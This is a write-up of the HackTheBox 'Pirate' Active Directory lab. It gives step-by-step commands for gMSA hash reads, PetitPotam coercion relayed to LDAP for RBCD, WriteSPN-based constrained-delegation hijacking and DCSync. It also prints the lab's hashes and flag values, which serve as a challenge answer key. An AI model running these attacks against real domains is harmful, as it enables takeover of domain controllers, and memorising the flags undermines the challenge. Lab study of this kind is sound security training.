---
title: HTB - Pirate
date: 2026-12-23
tags:
  - active-directory
  - gmsa
  - ntlm-relay
  - rbcd
  - constrained-delegation
  - writespn
  - hyper-v
categories:
  - HackTheBox
os: Windows
difficulty: Hard
description: "HTB Pirate (Hard). An assumed-breach AD maze: pre-Windows 2000 computer accounts give a foothold, which can read two gMSA passwords. The DC turns out to be a Hyper-V host hiding a second machine (WEB01) on an internal network, reached with a ligolo pivot. WEB01 still allows NTLMv1, so I coerce it over WebDAV and relay to LDAP for RBCD, impersonate Administrator for a shell, and loot a.white. The finish is the subtle one: a.white_adm has constrained delegation to WEB01 plus WriteSPN, so I hijack the DC's SPN to redelegate that delegation onto the domain controller itself and DCSync."
---

<p style="text-align:center">
  <img src="featured.png" alt="Pirate box" width="250">
</p>

> **TL;DR** - Assumed breach with `pentest:p3nt3st2025!&`. BloodHound and ADCS (an ESC17 template) go nowhere, but the pre-Windows 2000 computer accounts `MS01$` and `EXCH01$` have predictable passwords (lowercase of their name). `MS01$` can read two gMSA passwords, and the `gMSA_ADFS_prod$` account gets me a WinRM shell. The DC is actually a Hyper-V host with a hidden internal network, where `WEB01` lives. I ligolo in, and because WEB01 still allows NTLMv1 I coerce it over WebDAV and relay to LDAP with `--delegate-access` (RBCD), impersonate Administrator and land a shell (user.txt). Looting WEB01 gives `a.white`, who can ForceChangePassword `a.white_adm`. That account has constrained delegation to `http/WEB01` and WriteSPN over the computers, so I move WEB01's SPN onto the DC, redelegate the delegation to the DC itself, and DCSync for Administrator.

## Recon

This is an assumed-breach box, so I start with a set of creds, `pentest:p3nt3st2025!&`. Full scan first.

```bash
nmap -sV -sC -p- 10.129.5.42 -oN nmap/pirate
```

![](Images/Pirate-nmap1.png)
![](Images/Pirate-nmap2.png)

It's a domain controller (`pirate.htb`), so I added it to my `/etc/hosts`. With a valid user I ran BloodHound first.

```bash
bloodhound-python -u pentest -p 'p3nt3st2025!&' -ns 10.129.5.42 -d pirate.htb -c all
```

BloodHound showed nothing useful for what pentest can do, so I checked ADCS with certipy.

```bash
certipy find -u 'pentest@pirate.htb' -p 'p3nt3st2025!&' -dc-ip 10.129.5.42 -vulnerable -stdout
```

![](Images/Pirate-esc17.png)

There's a template vulnerable to **ESC17**. The catch with ESC17 is that it needs a victim to authenticate to something you control (like a WSUS or a relay target), and there was nothing like that here yet, so this was a dead end for now. It might be the intended way later, but I parked it.

Next I tried kerberoasting with the valid user.

```bash
nxc ldap 10.129.5.42 -u 'pentest' -p 'p3nt3st2025!&' --kerberoasting hashes.txt
```

![](Images/Pirate-kerberoasting.png)

Got 2 hashes but neither cracked.

## Pre-Windows 2000 computer accounts

ESC17 only issues certs for servers, so I checked the machine account quota to see if I could add my own computer.

```bash
nxc ldap DC01.pirate.htb -u pentest -p 'p3nt3st2025!&' -M maq
```

![](Images/Pirate-maq.png)

Quota is 10, so I added a computer.

```bash
addcomputer.py pirate.htb/'pentest':'p3nt3st2025!&' -computer-name 'HALLLLOW$' -computer-pass 'Password123' -dc-ip 10.129.5.42
```

![](Images/Pirate-comouteradd.png)

It worked, but trying to use it for the cert was another dead end. So back to enumerating, and I remembered [this trick](https://www.thehacker.recipes/ad/movement/builtins/pre-windows-2000-computers): **pre-Windows 2000 computer accounts have a predictable password**, which is just the lowercase of the account name. You can spot them by their `userAccountControl` (`4128` = `WORKSTATION_TRUST_ACCOUNT` + `PASSWD_NOTREQD`) and a `logonCount` of 0 (never used).

```bash
ldapsearch -x -H ldap://10.129.5.42 -D 'pentest@pirate.htb' -w 'p3nt3st2025!&' -b 'DC=pirate,DC=htb' '(&(userAccountControl=4128)(logonCount=0))' sAMAccountName userAccountControl logonCount pwdLastSet | tee results.txt
```

![](Images/Pirate-windows200.png)

Two of them, `MS01$` and `EXCH01$`. I checked BloodHound and EXCH01 had no useful rights, so I went for MS01. Its password is just `ms01`, so I requested a TGT.

```bash
impacket-getTGT 'pirate.htb/MS01$:ms01' -dc-ip 10.129.5.42
export KRB5CCNAME="$PWD/MS01\$.ccache"
nxc ldap DC01.pirate.htb -k --use-kcache
```

![](Images/Pirate-smb-nxc.png)

## Reading the gMSA passwords

Checking what MS01 can do, it can read the managed password of two gMSA accounts.

![](Images/Pirate-perms.png)

A gMSA (group Managed Service Account) is an account whose password is generated and rotated by AD itself, but any principal listed in its `PrincipalsAllowedToRetrieveManagedPassword` can pull the current NT hash straight out of the directory. MS01 is allowed on both, so I read them.

![](Images/Pirate-gmsa.png)

That gave me the NT hashes for `gMSA_ADCS_prod$:7ff44cbedce6485d6214f61b1aefa611` and `gMSA_ADFS_prod$:8655a2ee6500e11dc0d33a9f14e1804a`. Both are in Remote Management Users, so both get a WinRM shell.

![](Images/Pirate-nxcwinrm.png)

```bash
evil-winrm -i 10.129.5.42 -u 'gMSA_ADFS_prod$' -H 8655a2ee6500e11dc0d33a9f14e1804a
```

## Into the hidden network (Hyper-V)

Inside the host I enumerated and the only thing that stood out was `ipconfig`.

![](Images/Pirate-ipconfig.png)

Something was nagging at me. The nmap earlier had an unusual port, `2179`, which I'd never seen, and it turns out that's Hyper-V (VMConnect). Putting it together with the ipconfig, the DC is a Hyper-V host, and there's a Hyper-V virtual switch with the DC sitting at `192.168.100.1`. So there's a whole network I can't see yet. In BloodHound, the one computer I don't own is `WEB01`.

![](Images/Pirate-coomputers.png)

So WEB01 is probably living on that internal network. I set up a ligolo tunnel to reach it, then ran a ping sweep from the DC.

```powershell
$t = 1..254 | % { (New-Object Net.NetworkInformation.Ping).SendPingAsync("192.168.100.$_", 1000) }; [Threading.Tasks.Task]::WaitAll($t); $t.Result | ? { $_.Status -eq 'Success' } | % { $_.Address.IPAddressToString }
```

![](Images/Pirate-pingsweep.png)

Only one host alive, `192.168.100.2`. Through the tunnel I hit it with nxc to get its name.

```bash
nxc smb 192.168.100.2
```

![](Images/Pirate-nbxcweb.png)

It's WEB01, as expected. Added it to `/etc/hosts`. Since my gMSA accounts are in Remote Management Users on the DC, I guessed they'd work on WEB01 too.

```bash
nxc smb 192.168.100.2 -u 'gMSA_ADFS_prod$' -H 8655a2ee6500e11dc0d33a9f14e1804a
nxc winrm 192.168.100.2 -u 'gMSA_ADFS_prod$' -H 8655a2ee6500e11dc0d33a9f14e1804a
```

![](Images/Pirate-nxcweb1confirm.png)

They do. Given the account names, WEB01 is clearly running ADFS, which smells like a coercion path. For that I first wanted to know which NTLM version it speaks.

```powershell
Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -Name "LmCompatibilityLevel"
```

![](Images/Pirate-ntlmversion.png)

`LmCompatibilityLevel = 2` means the box will still send **NTLMv1**, which is exactly what we want, because NTLMv1 is weak enough to relay cleanly. Now I need a way to coerce it. There's a web server there, so I checked for WebDAV.

```bash
nxc smb web01.pirate.htb -u 'gMSA_ADFS_prod$' -H 8655a2ee6500e11dc0d33a9f14e1804a -M webdav
```

![](Images/Pirate-nxcwebdav.png)

WebDAV is up, which lets me coerce authentication over **HTTP** instead of SMB. That matters, because an HTTP-coerced auth can be relayed to LDAP without SMB signing getting in the way. So I add a DNS record pointing at my attacker host (needed so the coerced HTTP auth comes to me).

```bash
bloodyAD --host 192.168.100.1 -d pirate.htb -u 'gMSA_ADFS_prod$' \
  -p ':8655a2ee6500e11dc0d33a9f14e1804a' add dnsRecord malicious 10.10.16.24
```

![](Images/Pirate-dnsrecord.png)

## Coercing WEB01 and relaying to RBCD

Now I coerce WEB01 to authenticate to my `malicious` host over HTTP with PetitPotam, and relay that to the DC's LDAP with `--delegate-access`.

```bash
# relay first
sudo impacket-ntlmrelayx -t ldap://192.168.100.1 -smb2support --delegate-access

# then coerce
python3 PetitPotam.py -u 'gMSA_ADFS_prod$' -d pirate.htb -hashes :8655a2ee6500e11dc0d33a9f14e1804a 'malicious@80/asd' 192.168.100.2
```

![](Images/Pirate-ntlmrealy.png)

`--delegate-access` makes ntlmrelayx create a new computer account and configure **Resource-Based Constrained Delegation** so that account is allowed to impersonate anyone to WEB01. The relay gave me the new account `VDEBSBSV$:MO*WYm#^uEd)YpD`. With it I can S4U my way to a ticket as Administrator for WEB01.

```bash
getST.py -spn cifs/web01.pirate.htb -impersonate Administrator -dc-ip 192.168.100.1 'pirate.htb/VDEBSBSV$:MO*WYm#^uEd)YpD'
```

![](Images/Pirate-ticket.png)

```bash
export KRB5CCNAME=Administrator@cifs_web01.pirate.htb@PIRATE.HTB.ccache
psexec.py -k -no-pass web01.pirate.htb
```

Shell on WEB01, and the user flag.

![](Images/Pirate-uuserflag.png)

`0ec5af9d3e548e04b0a55eed3ac48cc9`

## Looting WEB01 -> a.white

There was a flag on `a.white`'s desktop, so that user has logged in here, and since I'm admin I can dump the local secrets.

```bash
impacket-secretsdump -k -no-pass 'pirate.htb/Administrator@web01.pirate.htb'
```

![](Images/Pirate-password.png)

That gave me `a.white:E2nvAOKSz5Xz2MJu`. In BloodHound, a.white can `ForceChangePassword` over the admin account `a.white_adm`.

![](Images/Pirate-forcehange.png)

And a.white_adm has `WriteSPN` over the computers.

![](Images/Pirate-writespn.png)

WriteSPN on machines I already own isn't useful on its own, so I looked at the full path to DA.

![](Images/Pirate-pathda.png)

## Redelegating to the DC (constrained delegation + WriteSPN)

This is the part worth slowing down on, and honestly the piece I had to go read about to finish the box. The picture is:

- `a.white_adm` is trusted for **constrained delegation with protocol transition** to `http/WEB01.pirate.htb`. On its own that only lets it impersonate users to that one service on WEB01.
- `a.white_adm` also has **WriteSPN** over the computer accounts, including `DC01$`.

Here's why combining them is game over. When you abuse constrained delegation (the `S4U2Proxy` step), the KDC authorizes the request by matching the SPN string in `msDS-AllowedToDelegateTo`, but it encrypts the resulting service ticket for whatever account currently **owns** that SPN. So if I take the SPN `http/WEB01.pirate.htb` and move it onto `DC01$`, then an S4U2Proxy for `http/WEB01.pirate.htb` hands me a ticket encrypted for the **domain controller**, impersonating Administrator. Pair that with the "alternate service" trick (the service name inside the ticket isn't validated by the service, so I can rewrite `http` to `cifs` on the same account) and I get a `cifs/dc01` ticket as Administrator. That's full access to the DC.

First I took over a.white_adm with the ForceChangePassword.

```bash
bloodyAD --host "10.129.5.42" -d "pirate.htb" -u "a.white" -p "E2nvAOKSz5Xz2MJu" set password "a.white_adm" "Password123"
nxc smb 10.129.5.42 -u a.white_adm -p 'Password123'
```

![](Images/Pirate-forcepassword.png)
![](Images/Pirate-changed.png)

Now the SPN juggling. An SPN has to be unique in the domain, so I can't just add `http/WEB01.pirate.htb` to the DC while WEB01 still holds it. My `addspn.py` was broken, so I did it with bloodyAD, but bloodyAD's `set` **replaces** the whole attribute, which means I had to re-list every existing SPN plus my new one each time (I had Claude lay the long lists out so I wouldn't typo one and break the DC). First I rewrite WEB01's SPNs so the `http/WEB01.pirate.htb` FQDN is no longer there.

```bash
bloodyAD --host 10.129.5.42 -d pirate.htb -u a.white_adm -p 'Password123' set object 'WEB01$' servicePrincipalName \
  -v 'tapinego/WEB01' -v 'tapinego/WEB01.pirate.htb' \
  -v 'WSMAN/WEB01' -v 'WSMAN/WEB01.pirate.htb' \
  -v 'HOST/WEB01.pirate.htb' -v 'RestrictedKrbHost/WEB01.pirate.htb' \
  -v 'HOST/WEB01' -v 'RestrictedKrbHost/WEB01' \
  -v 'TERMSRV/WEB01.pirate.htb' -v 'TERMSRV/WEB01' -v 'HTTP/WEB01'
```

Then I add `http/WEB01.pirate.htb` onto `DC01$` (again, re-listing all of the DC's real SPNs so nothing breaks).

```bash
bloodyAD --host 10.129.5.42 -d pirate.htb -u a.white_adm -p 'Password123' set object 'DC01$' servicePrincipalName \
  -v 'Hyper-V Replica Service/DC01' -v 'Hyper-V Replica Service/DC01.pirate.htb' \
  -v 'Microsoft Virtual System Migration Service/DC01' -v 'Microsoft Virtual System Migration Service/DC01.pirate.htb' \
  -v 'Microsoft Virtual Console Service/DC01' -v 'Microsoft Virtual Console Service/DC01.pirate.htb' \
  -v 'Dfsr-12F9A27C-BF97-4787-9364-D31B6C55EB04/DC01.pirate.htb' \
  -v 'ldap/DC01.pirate.htb/ForestDnsZones.pirate.htb' -v 'ldap/DC01.pirate.htb/DomainDnsZones.pirate.htb' \
  -v 'DNS/DC01.pirate.htb' -v 'GC/DC01.pirate.htb/pirate.htb' \
  -v 'RestrictedKrbHost/DC01.pirate.htb' -v 'RestrictedKrbHost/DC01' \
  -v 'RPC/21c2943d-6163-4df9-aff7-3d164aa2cfbb._msdcs.pirate.htb' \
  -v 'HOST/DC01/PIRATE' -v 'HOST/DC01.pirate.htb/PIRATE' -v 'HOST/DC01' \
  -v 'HOST/DC01.pirate.htb' -v 'HOST/DC01.pirate.htb/pirate.htb' \
  -v 'E3514235-4B06-11D1-AB04-00C04FC2DCD2/21c2943d-6163-4df9-aff7-3d164aa2cfbb/pirate.htb' \
  -v 'ldap/DC01/PIRATE' -v 'ldap/21c2943d-6163-4df9-aff7-3d164aa2cfbb._msdcs.pirate.htb' \
  -v 'ldap/DC01.pirate.htb/PIRATE' -v 'ldap/DC01' -v 'ldap/DC01.pirate.htb' -v 'ldap/DC01.pirate.htb/pirate.htb' \
  -v 'http/WEB01.pirate.htb'
```

With `http/WEB01.pirate.htb` now owned by the DC, I run the delegation. `-spn http/WEB01.pirate.htb` is what the delegation is allowed to target, `-altservice cifs/dc01.pirate.htb` rewrites it to a DC service, and `-impersonate Administrator` is who I become.

```bash
getST.py -spn 'http/WEB01.pirate.htb' -altservice 'cifs/dc01.pirate.htb' -impersonate Administrator -dc-ip 192.168.100.1 'pirate.htb/a.white_adm:Password123'
export KRB5CCNAME='Administrator@cifs_dc01.pirate.htb@PIRATE.HTB.ccache'
```

Now I have a `cifs/dc01` ticket as Administrator, so I DCSync the domain.

```bash
secretsdump.py -k -no-pass -just-dc dc01.pirate.htb
```

![](Images/Pirate-hashes.png)

The one I want is the Administrator NT hash, `598295e78bd72d66f837997baf715171`, and then it's just pass-the-hash.

```bash
evil-winrm -i 10.129.5.42 -u Administrator -H 598295e78bd72d66f837997baf715171
```

![](Images/Pirate-rootflag.png)

`395dda09228907053e5c214bfbfd8e9b`

## Kill chain summary

| Phase | Vector | Result |
|---|---|---|
| Recon | assumed breach, ESC17/kerberoast dead ends | `pentest` only |
| Foothold | pre-Windows 2000 computer accounts | `MS01$:ms01` |
| Lateral | MS01 reads gMSA managed passwords | `gMSA_ADFS_prod$` -> WinRM |
| Pivot | DC is a Hyper-V host, ligolo into 192.168.100.0/24 | reach `WEB01` |
| User | NTLMv1 + WebDAV coerce -> relay to LDAP (RBCD) | Administrator on WEB01 (user.txt) |
| Lateral | secretsdump WEB01 | `a.white` -> ForceChangePassword `a.white_adm` |
| Root | WriteSPN hijack + constrained delegation + altservice | `cifs/dc01` as Administrator -> DCSync (root.txt) |

## Final thoughts

What a box. This is the kind of Hard box that just keeps opening doors: pre-2000 accounts, gMSA reads, a Hyper-V host hiding a whole second machine, an NTLMv1 relay for RBCD, and then the delegation finale. I'll be straight, that last step is one I had to go and read about properly before it clicked, and it's genuinely clever: constrained delegation checks the SPN *string*, not who owns it, so if you can write SPNs you can redirect a delegation that was only ever meant for WEB01 onto the DC itself. Easily one of the most complete AD chains I've done, and the kind of box you learn a ton from even when you need a nudge at the end.
